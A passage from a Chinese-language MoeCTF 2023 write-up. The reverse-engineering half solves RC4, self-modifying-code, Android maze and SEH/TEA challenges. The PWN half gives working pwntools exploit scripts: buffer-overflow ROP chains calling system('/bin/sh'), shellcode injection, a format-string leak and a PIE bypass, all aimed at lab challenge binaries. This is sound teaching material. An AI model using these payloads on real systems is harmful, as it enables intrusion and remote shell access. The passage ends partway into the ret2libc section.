        printf("%02x ", a3[i]);
    }
    printf("\n");

    return 0;
}
```

ascii解密拿到flag moectf{y0u_r3a11y_understand_rc4!!!!}

## SMC

Self-Modifying Code顾名思义，工作起来分三步，编译的时候将函数的字节码加密插入程序，然后用VirtualProtect修改内存的保护(text段修改成可写的)，然后运行解密函数将这个函数解密

查询了一下，大多数smc相关的题目有关字节码加密的操作使用异或的挺多的

```c
int __cdecl main_0(int argc, const char **argv, const char **envp)
{
  char v4; // [esp+0h] [ebp-78h]
  char v5; // [esp+0h] [ebp-78h]
  char v6[104]; // [esp+Ch] [ebp-6Ch] BYREF

  sub_401087(aPlzInputYourFl, v4);
  sub_401023(aS, (char)v6);
  sub_4011E0();
  if ( sub_401050(v6) )
    sub_401087(aGood, v5);
  else
    sub_401087(aTryAgainPlease, v5);
  return 0;
}
```

前面的是vfprint和vfscanf

sub_4011E0(); return了一个 sub_401550()

```python
int sub_401550()
{
  int result; // eax
  int i; // [esp+4h] [ebp-1Ch]
  DWORD flOldProtect[2]; // [esp+18h] [ebp-8h] BYREF

  flOldProtect[1] = -858993460;
  flOldProtect[0] = (DWORD)malloc(8u);
  result = VirtualProtect((char *)&loc_4014D0 - (unsigned int)&loc_4014D0 % 0x1000, 0x1000u, 0x80u, flOldProtect);
  for ( i = 0; i < 122; ++i )
  {
    *((_BYTE *)&loc_4014D0 + i) ^= 0x66u;
    result = i + 1;
  }
  return result;
}
```

VirtualProtect修改了内存页的权限，可读可写可执行，并填充0xcccc初始化了，然后下面loc_4014D0 按字节异或0x66u 122次

使用ida中的script command把0x4014D0以及往后的121个字节处理一下

```python
for i in range(0x4014D0,0x40154a):
    patch_byte(i,get_wide_byte(i)^0x66)
```

出现了push ebp，下面的全是db,转成数组然后转code转function，注意第一个db的位置是4014D1

```python
int __cdecl sub_4014D1(int a1, char *Str)
{
  size_t i; // [esp+0h] [ebp-8h]
  int v4; // [esp+4h] [ebp-4h]

  v4 = 1;
  for ( i = 0; i < strlen(Str); ++i )
  {
    if ( ((unsigned __int8)(Str[i] + 57) ^ 0x39) != (unsigned __int8)byte_40A000[i] )
      v4 = 0;
  }
  return v4;
}
```

在if中是

```c
void __cdecl sub_401050(int a1)
{
  JUMPOUT(0x4014D0);
}
```

所以只需要把byte_40A000[i]异或一遍0x39 -57然后转ascii就能拿到flag

```python
flag = [0x9f, 0x91, 0xa7, 0xa5, 0x94, 0xa6, 0x8d, 0xb5, 0xa7, 0x9c, 0xa6, 0xa1, 0xbf, 0x91, 0xa4, 0x53, 0xa6, 0x53, 0xa5, 0xa3, 0x94, 0x9b, 0x91, 0x9e, 0x8f, 0x0, 0x0, 0x0]
flag = [i ^ 0x39 for i in flag]
flag = [i - 57 for i in flag]

for i in flag:
    print(chr(i),end="")
```

moectf{Self_Mod1f1cation}

## junk_code

sub_45A9A0(Str, 18) && sub_459EBF(v5, 18)中有call花指令影响ida分析，只需要patch 0x90(nop)掉ida就能正常分析了

```python
Str1 = 'hj`^oavt+pZm`h+q._'
Str1 = [ord(i) + 5 for i in Str1]

Str2 = [
    0x39, 0x12, 0x0E, 0x55, 0x39, 0x0C, 0x13, 0x08,
    0x0D, 0x39, 0x05, 0x56, 0x02, 0x55, 0x47, 0x47,
    0x47, 0x1B, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
]
Str2 = [int(i) ^ 0x66 for i in Str2]

for i in range(len(Str1)):
    print(chr(Str1[i]),end="")
for i in range(len(Str2)):
    print(chr(Str2[i]),end="")
```

## RUST

cargo是rust的包管理器

cargo new project_aaaa 创建一个项目

cargo bulid 构建 cargo run 运行

<https://rustwiki.org/zh-CN/book/> rust基础语法

反编译后的代码量比较多，对于容器还有一些函数的操作，会有很多类型校验，值校验的操作，所以伪代码会比较多

```rust
fn main() {
    let mut v28 = String::new();

    std::io::stdin().read_line(&mut v28).unwrap();

    let input = v28.trim_end();

    if input.len() != 30 {
        println!("Error: Input length must be 30 characters");
        std::process::exit(1);
    }

    let byte_array: Vec<u8> = vec![
        0xE5, 0xE7, 0xED, 0xEB, 0xFC, 0xEE, 0xF3, 0xDA,
        0xFD, 0xFB, 0xFC, 0xD7, 0xFA, 0xED, 0xFE, 0xD7,
        0xFF, 0xE1, 0xE4, 0xE4, 0xD7, 0xEA, 0xED, 0xD7,
        0xE9, 0xFF, 0xEE, 0xFD, 0xB9, 0xF5
    ];

    let mut v34: Vec<u8> = input.chars().map(|c| c as u8).collect();

    let mut v38 = true;

    for (i, &byte) in byte_array.iter().enumerate() {
        if byte ^ 0x88 != v34[i] {
            v38 = false;
            break;
        }
    }
    if v38 {
        println!("Success");
    } else {
        println!("Failure");
    }
    println!("");
}
```

大概是这样的一个逻辑

得到flag moectf{Rust_rev_will_be_awfu1}

## ezandroid

```java
String s = input.getText().toString();
                if (s.length() != 23) {
                    Toast.makeText(MainActivity.this.getApplicationContext(), "长度不对哦", 0).show();
                } else if (MainActivity.this.check(s) == 1) {
                    Context applicationContext = MainActivity.this.getApplicationContext();
                    Toast.makeText(applicationContext, "OK!RIGHT,flag is moectf{" + s + "}", 0).show();
                } else {
                    Toast.makeText(MainActivity.this.getApplicationContext(), "Try to reverse the native lib!", 0).show();
                }
```

```java
public native int check(String str);

static {
    System.loadLibrary("ezandroid");
}
```

根据hint去查询资料了解到jni的代码存储在lib目录下的.so文件里面，然后在调用这些函数之前分动态注册和静态注册，静态注册的话搜索一个完整路径的类名就能找到代码位置，动态注册的话在注册的位置一路找到引用反编译就能找到位置

存在jni_onload就是动态注册

```c
qword_3BF8 = sub_173C(v6, "com/doctor3/ezandroid/MainActivity");
    if ( qword_3BF8 )
    {
      if ( (sub_1770(v6, qword_3BF8, off_2938, 1LL) & 0x80000000) != 0 )
        v4 = -1;
      else
        v4 = 65540;
    }
```

这个sub_1770应该是注册的函数，off_2938应该是要找的东西

```c
                                        ; LOAD:0000000000000168↑o ...
.data.rel.ro:0000000000002938 off_2938        DCQ aCheck              ; DATA XREF: JNI_OnLoad+148↑o
.data.rel.ro:0000000000002938                                         ; "check"
.data.rel.ro:0000000000002940                 DCQ aLjavaLangStrin     ; "(Ljava/lang/String;)I"
.data.rel.ro:0000000000002948                 DCQ sub_17B4
```

能看到传参的类型 sub17B4就是check的实现

```c
bool __fastcall sub_D7C(_BYTE *inputString)
{
  _BYTE *v1; // x8
  bool v3; // [xsp+14h] [xbp-1Ch]
  char *flag; // [xsp+18h] [xbp-18h]
  _BOOL4 v6; // [xsp+2Ch] [xbp-4h]

  flag = &asc_3B50[18];
  while ( 2 )
  {
    v3 = 0;
    if ( *inputString )
      v3 = *flag != 42;
    if ( v3 )
    {
      v1 = inputString++;
      switch ( *v1 )
      {
        case 'a':
          --flag;
          continue;
        case 'd':
          ++flag;
          continue;
        case 's':
          flag += 15;
          continue;
        case 'w':
          flag -= 15;
          continue;
        default:
          v6 = 0;
          break;
      }
    }
    else
    {
      v6 = *flag == 35;
    }
    break;
  }
  return v6;
}
```

ws应该是上下移的意思，可以知道迷宫的宽度为15

```
***************
***@******#****
***.******.****
*...******.****
*.********.****
*.****.....****
*.****.********
*......********
***************
```

试了一下错了，重新看了一下，发现看的比较快 开头有个memcpy忽略了

```c
strcpy(
  v7,
  "******************@**************.************...****#..*****.********.*****.****.....*****.****.*********......****"
  "*******************");
v5 = __strlen_chk(v7, 0x88u);
__memcpy_chk(asc_3B50, v7, v5, 136LL);
```

asc_3B50就是看错的那个迷宫的地址

```
***************
***@***********
***.***********
*...****#..****
*.********.****
*.****.....****
*.****.********
*......********
***********
```

moectf{ssaassssdddddwwddddwwaa}

## GUI [有问题]

die显示是.net

```c
WndClass.lpfnWndProc = sub_450CDF;
```

这里设置了窗口过程的函数指针，他会处理窗口相关的信息

```c
LRESULT __stdcall sub_45BF90(HWND hWndParent, UINT Msg, WPARAM wParam, LPARAM lParam)
```

hWbdParent是窗口的句柄，msg是消息的id，这个wparam和lparam好像是会根据消息的不同穿过来不同的附加消息。

关键是这里，这里是有个c++类，ida将这个类平坦开了，显示很奇怪，所以还是从汇编的视图去分析逻辑

```c
if ( (unsigned __int16)wParam == 1 )
      {
        DlgItem = GetDlgItem(hWndParent, 2);
        GetWindowTextW(DlgItem, String, 1024);
        sub_450C94(String);
        v13 = 0;
        sub_450A0A(v7, v8);
        LOBYTE(v13) = 1;
        sub_450C94(a91);
        if ( (unsigned __int8)sub_4531AB(v7, v6) )
          MessageBoxW(hWndParent, Text, L"hint", 0);
        else
          MessageBoxW(hWndParent, L"Sorry, flag error.", L"hint", 0);
        sub_4529B8(v6);
        LOBYTE(v13) = 0;
        sub_4529B8(v7);
        v13 = -1;
        sub_4529B8(v8);
      }
```

从inputString开始分析，这里ecx看起来很奇怪，查询资料才知道这个ecx是一个this指针

```c
push    eax             ; hWnd
call    ds:GetWindowTextW
cmp     esi, esp
call    j___RTC_CheckEsp
```

```c
lea     eax, [ebp+String]
push    eax
lea     ecx, [ebp+var_498]
call    sub_450C94
mov     [ebp+var_4], 0
lea     eax, [ebp+var_498]
push    eax
lea     ecx, [ebp+var_4BC]
push    ecx
call    sub_450A0A
add     esp, 8
```

## unwind

这个题一开始咱遇到挺多问题的，不过也学会 seh的程序怎么分析，哪些操作会出现异常被try块捕获 动态调试 一点点找反调试函数的方法。

一开始我就从静态上分析，先去学习了SEH大概是怎么样的一个东西，然后明白了SEH会对我分析程序运行顺序流程有影响，所以我需要关注什么汇编代码会出现异常，try块捕获后会跳转到哪里。

```c
.text:00415908 ;   __try { // __except at loc_415928
.text:00415908                 mov     [ebp+ms_exc.registration.TryLevel], 0
.text:0041590F                 mov     large dword ptr ds:0, 0
.text:0041590F ;   } // starts at 415908
.text:00415919                 mov     [ebp+ms_exc.registration.TryLevel], 0FFFFFFFEh
.text:00415920                 jmp     short loc_41597A
```

这是第一个try块，这里往ds:0 写数据是会触发一个异常的，查询资料后知道, ds:0是操作系统捕获空指针解引用的地址，这个地址是受保护的，写数据会触发异常

```c
.text:00411820 sub_411820      proc near               ; CODE XREF: sub_4110FF↑j
.text:00411820
.text:00411820 var_E4          = dword ptr -0E4h
.text:00411820 var_10          = byte ptr -10h
.text:00411820 var_C           = dword ptr -0Ch
.text:00411820 var_4           = dword ptr -4
.text:00411820
.text:00411820                 push    ebp
.text:00411821                 mov     ebp, esp
.text:00411823                 sub     esp, 0D0h
.text:00411829                 push    ebx
.text:0041182A                 push    esi
.text:0041182B                 push    edi
.text:0041182C                 lea     edi, [ebp+var_10]
.text:0041182F                 mov     ecx, 4
.text:00411834                 mov     eax, 0CCCCCCCCh
.text:00411839                 rep stosd
.text:0041183B                 mov     eax, ___security_cookie
.text:00411840                 xor     eax, ebp
.text:00411842                 mov     [ebp+var_4], eax
.text:00411845                 mov     [ebp+var_C], offset loc_4112FD
.text:0041184C                 push    [ebp+var_C]
.text:0041184F                 push    large dword ptr fs:0
.text:00411856                 mov     large fs:0, esp
.text:0041185D                 int     3               ; Trap to Debugger
.text:0041185E                 mov     eax, [esp+0E4h+var_E4]
.text:00411861                 mov     large fs:0, eax
.text:00411867                 add     esp, 8
.text:0041186A                 pop     edi
.text:0041186B                 pop     esi
.text:0041186C                 pop     ebx
.text:0041186D                 mov     ecx, [ebp+var_4]
.text:00411870                 xor     ecx, ebp        ; StackCookie
.text:00411872                 call    j_@__security_check_cookie@4 ; __security_check_cookie(x)
.text:00411877                 add     esp, 0D0h
.text:0041187D                 cmp     ebp, esp
.text:0041187F                 call    j___RTC_CheckEsp
.text:00411884                 mov     esp, ebp
.text:00411886                 pop     ebp
.text:00411887                 retn
.text:00411887 sub_411820      endp
```

第二个异常的位置就是在这里，int3是 x86里面的一个软中断指令，用来触发断点异常，调试器会用这个int3实现断点功能(这有个坑，关于动态调试的)

然后得出的逻辑是 inputString char[] 64这么一个数据 -> 分成八个等长的子串 ->前四个使用tea1和key[]数组加密->后四个使用tea2和key[]数组加密-> cmp inputString flagString -> jz flag success

大概是这么一个逻辑

遇到的第一个问题是，这个tea1和tea2其实是一个东西，call的时候咱没看清楚函数名字(反编译插件显示有些问题，就去跟着两个tea encode写了一遍代码qaq 。不过发现在分析算法的时候，一开始总点关注对输入输出是怎么样的一个处理流程，然后再给偏移地址全部打上标签，然后就能很快分析清楚了qaq)

然后写了decode之后怎么解都是只能解出前半段，看来看去逻辑都没有问题，调试的话就会莫名其妙的闪退

从main开始往下单步会发现

```c
.text:0041589A                 call    j_@__CheckForDebuggerJustMyCode@4 ; __CheckForDebuggerJustMyCode(x)
.text:0041589F                 call    sub_4113E3
.text:004158A4                 mov     esi, esp
.text:004158A6                 push    offset Buffer   ; "Welcome to moectf2023!!! Now you find Y"...
```

运行到4113E3就会闪退，跟进去看一下

```c
.text:004117B7                 push    offset ModuleName ; "Ntdll"
.text:004117BC                 call    ds:GetModuleHandleA
```

```
.text:004117FF                 .text:004117FF                 call    [ebp+var_14]
```

发现这里面加载了ntdll ，然后在这里call [ebp+var_14]退出了把这个sub_4113E3 nop掉发现能往下调试了

下面作用类似于scanf 获取输入的函数里面也会闪退

```c
.text:00411890 ; int __cdecl sub_411890(char *Format, char)
.text:00411890 sub_411890      proc near               ; CODE XREF: sub_4113CA↑j
.text:00411890
.text:00411890 Format          = dword ptr  8
.text:00411890 arg_4           = byte ptr  0Ch
.text:00411890
.text:00411890                 push    ebp
.text:00411891                 mov     ebp, esp
.text:00411893                 sub     esp, 0C0h
.text:00411899                 push    ebx
.text:0041189A                 push    esi
.text:0041189B                 push    edi
.text:0041189C                 mov     edi, ebp
.text:0041189E                 xor     ecx, ecx
.text:004118A0                 mov     eax, 0CCCCCCCCh
.text:004118A5                 rep stosd
.text:004118A7                 mov     ecx, offset unk_41C063
.text:004118AC                 call    j_@__CheckForDebuggerJustMyCode@4 ; __CheckForDebuggerJustMyCode(x)
.text:004118B1                 call    sub_4113E3
.text:004118B6                 mov     eax, dword ptr [ebp+arg_4]
.text:004118B9                 push    eax             ; char
.text:004118BA                 mov     ecx, [ebp+Format]
.text:004118BD                 push    ecx             ; Format
.text:004118BE                 call    sub_4113C5
.text:004118C3                 add     esp, 8
.text:004118C6                 pop     edi
.text:004118C7                 pop     esi
.text:004118C8                 pop     ebx
.text:004118C9                 add     esp, 0C0h
.text:004118CF                 cmp     ebp, esp
.text:004118D1                 call    j___RTC_CheckEsp
.text:004118D6                 mov     esp, ebp
.text:004118D8                 pop     ebp
.text:004118D9                 retn
.text:004118D9 sub_411890      endp
```

call sub_4113E3 这个地方，下面还有个call那个是获取输入的

```c
.text:004117B7                 push    offset ModuleName ; "Ntdll"
.text:004117BC                 call    ds:GetModuleHandleA

.text:004117F1                 call    ds:GetCurrentThread

.text:004117FF                 call    [ebp+var_14]
```

这里也加载了ntdll 获取了线程，在call [ebp+var_14] 这断掉了，nop掉call sub_4113E3后程序能正常调试了

上面说的坑是，在nop掉这些东西后开始调试程序，他只能从start开始，start里面有一个int3，我看这个也没有什么影响，就给他抛出了，后面到了程序逻辑里面，程序逻辑里面也有个int3，ida自动给我抛出了。一开始start那不抛出int3他就没有什么问题

动态了之后才知道，inputString 后32位 encode了两次，所以第一次写脚本只能解出一半

```python
def decrypt(ciphertext, key):
    v0, v1 = ciphertext
    k0, k1, k2, k3 = key
    sum_ = 0xC6EF3720
    for _ in range(32):
        v1 -= ((v0 << 4) + k2) ^ (v0 + sum_) ^ ((v0 >> 5) + k3)
        v1 = v1 & 0xFFFFFFFF
        v0 -= ((v1 << 4) + k0) ^ (v1 + sum_) ^ ((v1 >> 5) + k1)
        v0 = v0 & 0xFFFFFFFF
        sum_ -= 0x9E3779B9
        sum_ = sum_ & 0xFFFFFFFF
    return (v0, v1)

def key_to_integers(key_str):
    padded_key = key_str.ljust(16, '\0')
    return tuple(int.from_bytes(padded_key[i:i+4].encode(), 'little') for i in range(0, len(padded_key), 4))

def data_bytes_to_tuples(data_bytes):
    data_list = [int.from_bytes(data_bytes[i:i+4], 'little') for i in range(0, len(data_bytes), 4)]
    return list(zip(data_list[::2], data_list[1::2]))

def tuples_to_bytes(data_tuples):
    byte_list = [item.to_bytes(4, 'little') for sublist in data_tuples for item in sublist]
    return b''.join(byte_list)

keys = ["DX3906", "doctor3", "FUX1AOYUN", "R3verier"]
key_integers = [key_to_integers(key) for key in keys]

flag1 = [90, 227, 107, 228, 6, 135, 2, 79, 67, 223, 205, 193, 119, 152, 107, 219, 143, 56, 67, 153, 227, 147, 34, 181, 35, 253, 176, 28, 229, 227, 238, 206]
flag2 = [47, 29, 173, 43, 164, 21, 152, 249, 216, 235, 37, 250, 107, 33, 183, 114, 185, 3, 51, 46, 217, 76, 235, 123, 245, 167, 72, 249, 144, 157, 56, 252]

# flag1 decode
f1 = data_bytes_to_tuples(flag1)
decrypted_data_list_1 = [decrypt(data_tuple, key_integer) for data_tuple, key_integer in zip(f1, key_integers)]
decrypted_bytes_1 = tuples_to_bytes(decrypted_data_list_1)
decrypted_string_1 = decrypted_bytes_1.decode(errors='replace')

# flag2 decode1
f2 = data_bytes_to_tuples(flag2)
decrypted_data_list_2_1st = [decrypt(data_tuple, key_integer) for data_tuple, key_integer in zip(f2, key_integers)]
decrypted_bytes_2_1st = tuples_to_bytes(decrypted_data_list_2_1st)

#flag2 decode2
f2_2nd = data_bytes_to_tuples(decrypted_bytes_2_1st)
decrypted_data_list_2_2nd = [decrypt(data_tuple, key_integer) for data_tuple, key_integer in zip(f2_2nd, key_integers)]
decrypted_bytes_2_2nd = tuples_to_bytes(decrypted_data_list_2_2nd)
decrypted_string_2_2nd = decrypted_bytes_2_2nd.decode(errors='replace')

result = decrypted_string_1 + decrypted_string_2_2nd

print(result)
```

得到flag moectf{WoOo00Oow_S0_interesting_y0U_C4n_C41l_M3tW1c3_BY_Unw1Nd~}

unwind栈展开的例子

```c
#include <iostream>
#include <stdexcept>

class ClassA {
public:
    ClassA() { std::cout << "ClassA constructed.\n"; }
    ~ClassA() { std::cout << "ClassA destructed.\n"; }
};

class ClassB {
public:
    ClassB() { std::cout << "ClassB constructed.\n"; }
    ~ClassB() { std::cout << "ClassB destructed.\n"; }
};

class ClassC {
public:
    ClassC() {
        std::cout << "ClassC constructed.\n";
        throw std::runtime_error("Exception from ClassC constructor");
    }
    ~ClassC() { std::cout << "ClassC destructed.\n"; }
};

int main() {
    try {
        ClassA a;
        ClassB b;
        ClassC c;
    }
    catch (const std::exception& e) {
        std::cout << "Caught exception: " << e.what() << std::endl;
    }
    return 0;
}
```

## EZNET[未解决-没思路]

# PWN

## test_nc

查看gift提示flag是隐藏的，ls -al 发现.flag cat

moectf{BEgOXB3-Sk6bTQrihNqE5rw4G46OQIHS}

## baby_calculator

后面发现flag出不来，是因为有个换行符，recvline到换行符就停了，用recvrepeat设置个超时时间就读出来了

```python
from pwn import *
import re

pattern = r"(\d+)\s*([\+\-\*\/])\s*(\d+)\s*=\s*(\d+)"

p = remote('192.168.144.193',56098)
p.recvregex(b'Now..start!\n')

for i in range(100):
    print(p.recvline()) ; print(p.recvline())

    s = p.recvline().decode('utf-8')
    match = re.search(pattern, s)

    n1, operator, n2, r = match.groups()
    n1, n2 , r = int(n1) ,int(n2) , int(r)
    print(n1, operator, n2, r)

    if operator == '+':
        n1 = n1 + n2
    elif operator == '-':
        n1 = n1 - n2

    if(r == n1):
        p.sendline(b'BlackBird\n')
    else:
        p.sendline(b'WingS\n')

print(p.recvrepeat(5))
```

moectf{H4ve_y0u_rea11y_useD_Pwnt00ls??????}

## fd

<https://wiyi.org/linux-file-descriptor.html>

<https://www.cnblogs.com/love-jelly-pig/p/10048483.html>

去查询了一下资料，当进程打开一个文件内核会返回一个FILE Descriptor,进程可以通过fd对文件进行操作

这个程序的意思是输入fd,然后通过fd读数据输出，fd 0 1 2都被系统占用了分别是stdin stdout stderr,所以3是flag。

fd被销毁前通过dup2函数将文件描述符复制到了new_fd。new_fd = 4 * 3 | 0x29A。new_fd =670,所以只需要传入670就能将flag读出来

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int input; // [rsp+4h] [rbp-6Ch] BYREF
  int fd; // [rsp+8h] [rbp-68h]
  int new_fd; // [rsp+Ch] [rbp-64h]
  char flag[80]; // [rsp+10h] [rbp-60h] BYREF
  unsigned __int64 v8; // [rsp+68h] [rbp-8h]

  v8 = __readfsqword(0x28u);
  input = 0;
  init();
  puts("Do you know fd?");
  fd = open("./flag", 0, 0LL);
  new_fd = (4 * fd) | 0x29A;
  dup2(fd, new_fd);
  close(fd);
  puts("Which file do you want to read?");
  puts("Please input its fd: ");
  __isoc99_scanf("%d", &input);
  read(input, flag, 0x50uLL);
  puts(flag);
  return 0;
}
```

```
moectf{3H1lDl8GIZHEi0_IWpA4krCAChNI3bpd}
```

## int_overflow

<https://ctf-wiki.org/pwn/linux/user-mode/integeroverflow/introduction/>

int32溢出的原理是进位的时候把最高位的正负符号位改变了，所以变成负数了。

所以要计算变成-114514，要明白 i32的大小范围 2**31 -1。-1是因为有个0

所以只需要计算2**32 - 114514 就能求出溢出到-114514需要输入多少，得到4294852782

```c
void __cdecl vuln()
{
  int n; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v1; // [rsp+8h] [rbp-8h]

  v1 = __readfsqword(0x28u);
  puts("Welcome to Moectf2023.");
  puts("Do you know int overflow?");
  puts("Can you make n == -114514 but no '-' when you input n.");
  puts("Please input n:");
  get_input(&n);
  if ( n == -114514 )
    backdoor();
  puts("Maybe you should search and learn it.");
}
```

```
moectf{6iD1QTUJSScIKT-_6vm-6nWQs8GvJK6-}
```

## ret2text_32

```c
ssize_t vuln()
{
  size_t nbytes; // [esp+Ch] [ebp-5Ch] BYREF
  char buf[84]; // [esp+10h] [ebp-58h] BYREF

  puts("Welcome to my stack in MoeCTF2023!");
  puts("What's your age?");
  __isoc99_scanf("%d", &nbytes);
  puts("Now..try to overflow!");
  return read(0, buf, nbytes);
}
```

程序里面有plt system的，有个/bin/sh的gadget
这里只需要计算buf到返回地址的距离，system填充栈底下的返回地址，然后填充system的返回地址还有/bin/sh的地址，就能将/bin/sh传参到system

```python
from pwn import *

ip = "127.0.0.1"
port = 58873
p = remote(ip, port)
# p = process("./pwn")

line = p.recvline() ;print(line) # Welcome to my stack in MoeCTF2023!
line = p.recvline() ;print(line) # What's your age?

system_addr = 0x8049070 # plt func system
command_addr = 0x804c02c # /bin/sh addr

# offset = char buf[84] + var_4 4 byte = s ; s + 4 = r
payload = b'A' * (84 + 4 + 4)
payload += p32(system_addr)
payload += b'C' * 4
payload += p32(command_addr)

p.sendline(str(len(payload)).encode())
line = p.recvline() ;print(line) # What's your age?

p.sendline(payload)

p.interactive()
```

```
moectf{eV9akrlQlwtJVvpBAk45YMO18UHvBv4n}
```

## ret2text_64

咱是笨蛋，因为64位栈对齐想了好久 <https://blog.csdn.net/hu_c_t_f/article/details/131902515>

64位使用rdi传第一个参数 传参的顺序分别是rdi rsi rdx rcx r8 r9，所以需要找一个pop rdi ret的gadget

使用ROPgadget –binary pwn | grep pop | grep rdi 就能筛选

offset + ret + gadget + /bin/sh + func system()

```python
from pwn import *

ip = "localhost"
port = 50215
p = remote(ip, port)
# p = process("./pwn")

line =  p.recvline() ;print(line)
line =  p.recvline() ;print(line)
line =  p.recvline() ;print(line)

string_addr = 0x404050 # bin/sh address
gadget_addr = 0x4011be   # pop rdi ret
system_addr = 0x401090 # system(char * command) address
ret_addr = 0x040101a # ret addr

payload = b'A' * (80 + 8) # offset buf[80] + 8 = r
payload += p64(ret_addr) #64位 gadget中有个ret 消耗了8字节，这里需要再ret一次保持栈对齐
payload += p64(gadget_addr)
payload += p64(string_addr)
payload += p64(system_addr)

p.sendline(str(len(payload)).encode())

line =  p.recvline() ;print(line)

p.sendline(payload)

p.interactive()
```

```
moectf{KsAymn0LqrzuRUcO3QI71N_u3UzZz1m7}
```

## shellcode_level0

这里的意思是，我传进去的数据会先放到rbp+var_70的位置，然后下面会call我传进去的数据，查询了一下然后根据题目的提示，我只需要用pwntools中的shellcraft来生成shellcode然后sendline过去就好了

```c
lea     rax, [rbp+var_70]
mov     rdi, rax
mov     eax, 0
call    _gets
lea     rax, [rbp+var_70]
mov     [rbp+var_78], rax
mov     rdx, [rbp+var_78]
mov     eax, 0
call    rdx
```

```python
from pwn import *

ip = "192.168.1.111"
port = 58988
p = remote(ip, port)
context(arch='amd64', os='linux')
# p = process("./shellcode_level0")

shellcode  =  asm(shellcraft.sh())
payload = shellcode

p.sendline(payload)

p.interactive()
```

这里要先设置一下context函数，设置好平台再生成shellcode sendline过去

```
moectf{ddP0bHRsw_l0B6HQnDFtG62TOXAVXFv6}
```

## shellcode_level1

mmap和mprotect函数是干嘛用的？我的shellcode怎么没有执行权限？

mmap是类似于malloc但是可以指定内存的读写执行权限是怎么样的，然后mprotect是在已经分配好的内存上面修改内存的权限

在case4里面7的意思是PROT_READ | PROT_WRITE | PROT_EXEC 的结果，可读可写可执行

```
int mprotect(void *addr, size_t len, int prot);
mprotect(paper4, 0x1000uLL, 7);
```

然后只需要case4 shellcode就没问题了，pwntools脚本是这样写的

```python
import posixpath
from pwn import *

ip = "192.168.129.194"
port = 57941
p = remote(ip, port)
# p = process("./shellcode_level1")

context(arch='amd64', os='linux')

line = p.recvline(); print(line) # Which paper will you choose?

p.sendline(b'4') # mprotect(paper4, 0x1000uLL, 7);

line = p.recvline(); print(line) # what do you want to write?

shellcode  =  asm(shellcraft.sh()) ; payload = shellcode
p.sendline(payload) #

p.interactive()
```

## uninitialized_key

```c
void __cdecl get_name()
{
  int age; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v1; // [rsp+8h] [rbp-8h]

  v1 = __readfsqword(0x28u);
  age = 0;
  puts("Please input your age:");
  __isoc99_scanf("%d", &age);
  printf("Your age is %d.\n", (unsigned int)age);
}
```

```c
void __cdecl get_key()
{
  int key; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v1; // [rsp+8h] [rbp-8h]

  v1 = __readfsqword(0x28u);
  puts("Please input your key:");
  __isoc99_scanf("%5d", &key);
  if ( key == 114514 )
  {
    puts("This is my flag.");
    system("cat flag");
  }
}
```

key和age在栈中的地址一样的，所以只需要在get_name中设置age变量为114514，然后scanf这里输入一个非数字的符号，就不会初始化，比如说=号

```
moectf{V5glae83rq6G1nSbZa6pGtWaflnHjE1U}
```

## format_level0

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int fd; // [esp+0h] [ebp-B0h]
  char flag[80]; // [esp+4h] [ebp-ACh] BYREF
  char name[80]; // [esp+54h] [ebp-5Ch] BYREF
  unsigned int v7; // [esp+A4h] [ebp-Ch]
  int *p_argc; // [esp+A8h] [ebp-8h]

  p_argc = &argc;
  v7 = __readgsdword(0x14u);
  init();
  memset(flag, 0, sizeof(flag));
  memset(name, 0, sizeof(name));
  fd = open("flag", 0, 0);
  if ( fd == -1 )
  {
    puts("open flag error!");
    exit(0);
  }
  read(fd, flag, 0x50u);
  close(fd);
  puts("Please input your name:");
  read(0, name, 0x50u);
  printf("Your name is: ");
  printf(name);
  return 0;
}
```

搜索后发现 printf(name)这里存在格式化字符串漏洞，可以用%x来泄露栈上的数据，没有加参数列表似乎是从栈起始地址开始读，%x是以16进制输出数据，32位是4字节。

payload

```
%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x
```

linux上是小端序存储，所以需要反转一下变成大端序显示

```python
flag = "ff886d4c.50.56648362.ff886e74.0.3.63656f6d.617b6674.4c4c5059.67426344.6e577272.70453348.484b5041.784f3151.64774731.7d515737.a.0.0.0.0.0.0.0.0.0.252e7825"
flag = flag.split('.')

def convert(segment):
    return segment[6:8] + segment[4:6] + segment[2:4] + segment[0:2]

decoded_str_big_endian = ''.join(bytes.fromhex(convert(flag)).decode('ascii', errors='ignore') for flag in flag if len(flag) == 8)

print(decoded_str_big_endian)
```

```
moectf{aYPLLDcBgrrWnH3EpAPKHQ1Ox1Gwd7WQ}
```

## PIE_enabled

查询了一下PIE是一种程序每次运行时候都能加载到不同内存地址的技术，每次加载整个程序中的代码数据和堆栈都会随机化

然后这里把vuln函数的地址打印了出来，查询资料后发现，pie是基地址会变，但是偏移地址是不变的，可以用这里打印的vuln的地址计算出基地址然后用偏移地址来确定数据和函数的位置

```c
ssize_t vuln()
{
  char buf[80]; // [rsp+0h] [rbp-50h] BYREF

  puts("This time i will give u a gift!\n");
  printf("Vuln's address is:%p\n", vuln);
  return read(0, buf, 0x100uLL);
}
```

具体怎么操作我是看这篇文章学会的
<https://ir0nstone.gitbook.io/notes/types/stack/pie/pie-exploit>

首先需要将context.binary 设置成 ELF(./pwn)

elf.address = vuln - elf.sym[‘vuln’] 这里根据elf的符号表的偏移 算出基地址

下面payload中gadget只需要加上elf.address 这个基地址就可以了

```python
from pwn import *

#
ip = "192.168.1.129"
port = 57376
elf = context.binary = ELF('./pwn')
# p = process()
p = remote(ip, port)

line = p.recvuntil(b"This time i will give u a gift!\n"); print(line) # This time i will give u a gift!\n
line = p.recvuntil(b"Vuln's address is:"); print(line) # Vuln's address is:%p\n

line = p.recvline(); print(line)
line = line.replace(b"\n", b""); print(line)

vuln = int(line, 16)
elf.address = vuln - elf.sym['vuln']

payload = b'a' * (80 + 8) # offset = buf[80] + 8(byte) = r

payload += p64(elf.address + 0x00101a) # ret_address
payload += p64(elf.address + 0x001323) # gadget_address pop rdi ; ret
payload += p64(elf.address + 0x004010) # /bin/sh address
payload += p64(elf.sym['system'])

p.sendline(payload)

p.interactive()
```

```
moectf{3N3evVehPhOpH9nNLAd6KmD_Z8jhY36t}
```

## ret2libc

```c
ssize_t vuln()
{
  char buf[80]; // [rsp+0h] [rbp-50h] BYREF

